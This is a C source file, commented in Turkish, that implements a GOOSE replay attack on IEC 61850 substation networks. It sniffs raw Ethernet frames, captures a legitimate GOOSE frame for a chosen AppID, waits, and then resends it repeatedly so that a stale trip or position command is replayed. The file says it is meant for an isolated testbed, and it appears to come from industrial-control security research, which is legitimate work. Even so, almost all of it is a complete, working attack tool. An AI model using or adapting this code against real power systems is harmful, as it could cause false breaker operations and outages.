/*
 * ============================================================================
 *  goose_replay.c — GOOSE Replay saldirisi (Vektor 2)
 * ============================================================================
 *  TESTBED / EGITIM AMACLIDIR. Yalnizca izole laboratuvar ortaminda
 *  (process bus VLAN10) kullanilmalidir.
 *
 *  Calisma:
 *    1. Arayuzde EtherType 0x88B8 (GOOSE) cercevelerini dinler.
 *    2. Verilen AppID'ye sahip ILK mesru cerceveyi yakalar ve saklar.
 *    3. -w saniye bekler (bu arada mesru sistem baska bir duruma gecmis olur).
 *    4. Yakalanan baytlari aynen -c kez yeniden gonderir (replay).
 *       Boylece eski taze gorunen bir Trip/Pos cercevesi yeniden oynatilir.
 *
 *  Kullanim:
 *    ./goose_replay -i eth0 -a 0x8001 -w 3 -c 10 -p 100
 *      -i <iface>   Arayuz (varsayilan: eth0)
 *      -a <appid>   Yakalanacak AppID, hex (varsayilan: 0x8001)
 *      -w <s>       Yakalama sonrasi bekleme (varsayilan: 2)
 *      -c <adet>    Replay kopya sayisi (varsayilan: 10)
 *      -p <ms>      Kopyalar arasi bekleme (varsayilan: 100)
 *      -t <s>       Yakalama icin azami bekleme (varsayilan: 15)
 *
 *  Cikti:
 *    logs/attack_log.csv -> <ts>,goose_replay,<appid>,<stNum>,<sqNum>,<idx>,SENT
 * ============================================================================
 */
#define _DEFAULT_SOURCE 1

#include <arpa/inet.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <net/if.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <time.h>
#include <unistd.h>

#define ETH_GOOSE 0x88B8
#define ETH_VLAN 0x8100
#define MAX_FRAME 2048
#define ATTACK_LOG "logs/attack_log.csv"

static volatile int running = 1;

static void on_sig(int s) { (void)s; running = 0; }

static void now_ts(char *buf, size_t len) {
  struct timeval tv;
  gettimeofday(&tv, NULL);
  struct tm *t = localtime(&tv.tv_sec);
  char base[32];
  strftime(base, sizeof(base), "%Y-%m-%dT%H:%M:%S", t);
  snprintf(buf, len, "%s.%03ld", base, tv.tv_usec / 1000);
}

static void log_replay(uint16_t appid, unsigned st, unsigned sq, unsigned idx) {
  FILE *f = fopen(ATTACK_LOG, "a");
  if (!f) return;
  char ts[64];
  now_ts(ts, sizeof(ts));
  fprintf(f, "%s,goose_replay,0x%04X,%u,%u,%u,SENT\n", ts, appid, st, sq, idx);
  fclose(f);
}

int main(int argc, char **argv) {
  const char *iface = "eth0";
  unsigned appid = 0x8001;
  int wait_s = 2;
  int count = 10;
  int period_ms = 100;
  int capture_timeout = 15;

  for (int i = 1; i < argc; i++) {
    if (strcmp(argv[i], "-i") == 0 && i + 1 < argc) iface = argv[++i];
    else if (strcmp(argv[i], "-a") == 0 && i + 1 < argc) appid = (unsigned)strtoul(argv[++i], NULL, 0);
    else if (strcmp(argv[i], "-w") == 0 && i + 1 < argc) wait_s = atoi(argv[++i]);
    else if (strcmp(argv[i], "-c") == 0 && i + 1 < argc) count = atoi(argv[++i]);
    else if (strcmp(argv[i], "-p") == 0 && i + 1 < argc) period_ms = atoi(argv[++i]);
    else if (strcmp(argv[i], "-t") == 0 && i + 1 < argc) capture_timeout = atoi(argv[++i]);
    else if (strcmp(argv[i], "-h") == 0) {
      printf("Kullanim: %s [-i iface] [-a appid] [-w bekleme_s] [-c adet] [-p ms] [-t yakalama_s]\n", argv[0]);
      return 0;
    }
  }

  signal(SIGINT, on_sig);
  signal(SIGTERM, on_sig);

  int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
  if (fd < 0) {
    perror("[HATA] socket(AF_PACKET)");
    return 1;
  }

  struct ifreq ifr;
  memset(&ifr, 0, sizeof(ifr));
  snprintf(ifr.ifr_name, sizeof(ifr.ifr_name), "%s", iface);
  if (ioctl(fd, SIOCGIFINDEX, &ifr) < 0) {
    perror("[HATA] SIOCGIFINDEX");
    close(fd);
    return 1;
  }
  int ifindex = ifr.ifr_ifindex;

  struct sockaddr_ll bindaddr;
  memset(&bindaddr, 0, sizeof(bindaddr));
  bindaddr.sll_family = AF_PACKET;
  bindaddr.sll_protocol = htons(ETH_P_ALL);
  bindaddr.sll_ifindex = ifindex;
  if (bind(fd, (struct sockaddr *)&bindaddr, sizeof(bindaddr)) < 0) {
    perror("[HATA] bind");
    close(fd);
    return 1;
  }

  printf("========================================================\n");
  printf(" GOOSE REPLAY ARACI — yalnizca izole testbed ortami\n");
  printf("========================================================\n");
  printf(" Arayuz : %s\n", iface);
  printf(" AppID  : 0x%04X\n", appid);
  printf(" Bekleme: %d s (yakalama sonrasi)\n", wait_s);
  printf(" Kopya  : %d x %d ms\n", count, period_ms);
  printf("--------------------------------------------------------\n");

  /* 1) Yakalama */
  unsigned char frame[MAX_FRAME];
  ssize_t flen = -1;
  struct timeval t_start, t_now;
  gettimeofday(&t_start, NULL);
  printf("[CAPTURE] Mesru GOOSE cercevesi bekleniyor (AppID 0x%04X)...\n", appid);

  while (running) {
    gettimeofday(&t_now, NULL);
    if (t_now.tv_sec - t_start.tv_sec > capture_timeout) break;

    unsigned char buf[MAX_FRAME];
    struct sockaddr_ll sll;
    socklen_t slen = sizeof(sll);
    ssize_t n = recvfrom(fd, buf, sizeof(buf), 0, (struct sockaddr *)&sll, &slen);
    if (n < 14) continue;
    if (sll.sll_pkttype == PACKET_OUTGOING) continue;

    uint16_t eth = (uint16_t)((buf[12] << 8) | buf[13]);
    int off = 14;
    if (eth == ETH_VLAN && n >= 18) {
      eth = (uint16_t)((buf[16] << 8) | buf[17]);
      off = 18;
    }
    if (eth != ETH_GOOSE || n < off + 2) continue;
    uint16_t fappid = (uint16_t)((buf[off] << 8) | buf[off + 1]);
    if (fappid != appid) continue;

    memcpy(frame, buf, (size_t)n);
    flen = n;

    /* GOOSE header: appid(2) len(2) resv(4) timeAllowedToLive(2) ...
       stNum ve sqNum offsetleri goID uzunluguna baglidir; rapor icin
       yalnizca yakalanan ilk baytlardan kaba deger okunur. */
    printf("[CAPTURE] Yakalandi: %zd bayt, AppID=0x%04X, src=%02X:%02X:%02X:%02X:%02X:%02X\n",
           n, fappid, buf[6], buf[7], buf[8], buf[9], buf[10], buf[11]);
    break;
  }

  if (flen < 0) {
    printf("[HATA] Zaman asimi: uygun GOOSE cercevesi yakalanamadi.\n");
    close(fd);
    return 2;
  }

  /* 2) Bekleme: mesru sistem bu arada baska duruma gecsin */
  printf("[WAIT] %d s bekleniyor...\n", wait_s);
  for (int i = 0; i < wait_s * 10 && running; i++) usleep(100000);

  /* 3) Replay */
  struct sockaddr_ll dst;
  memset(&dst, 0, sizeof(dst));
  dst.sll_family = AF_PACKET;
  dst.sll_ifindex = ifindex;
  dst.sll_halen = 6;
  memcpy(dst.sll_addr, frame, 6);

  int sent = 0;
  for (int i = 0; i < count && running; i++) {
    ssize_t rc = sendto(fd, frame, (size_t)flen, 0, (struct sockaddr *)&dst, sizeof(dst));
    if (rc >= 0) sent++;
    log_replay((uint16_t)appid, 0, 0, (unsigned)(i + 1));
    if (period_ms > 0) usleep((useconds_t)period_ms * 1000);
  }

  close(fd);
  printf("[BITTI] %d/%d replays gonderildi.\n", sent, count);
  return sent > 0 ? 0 : 1;
}
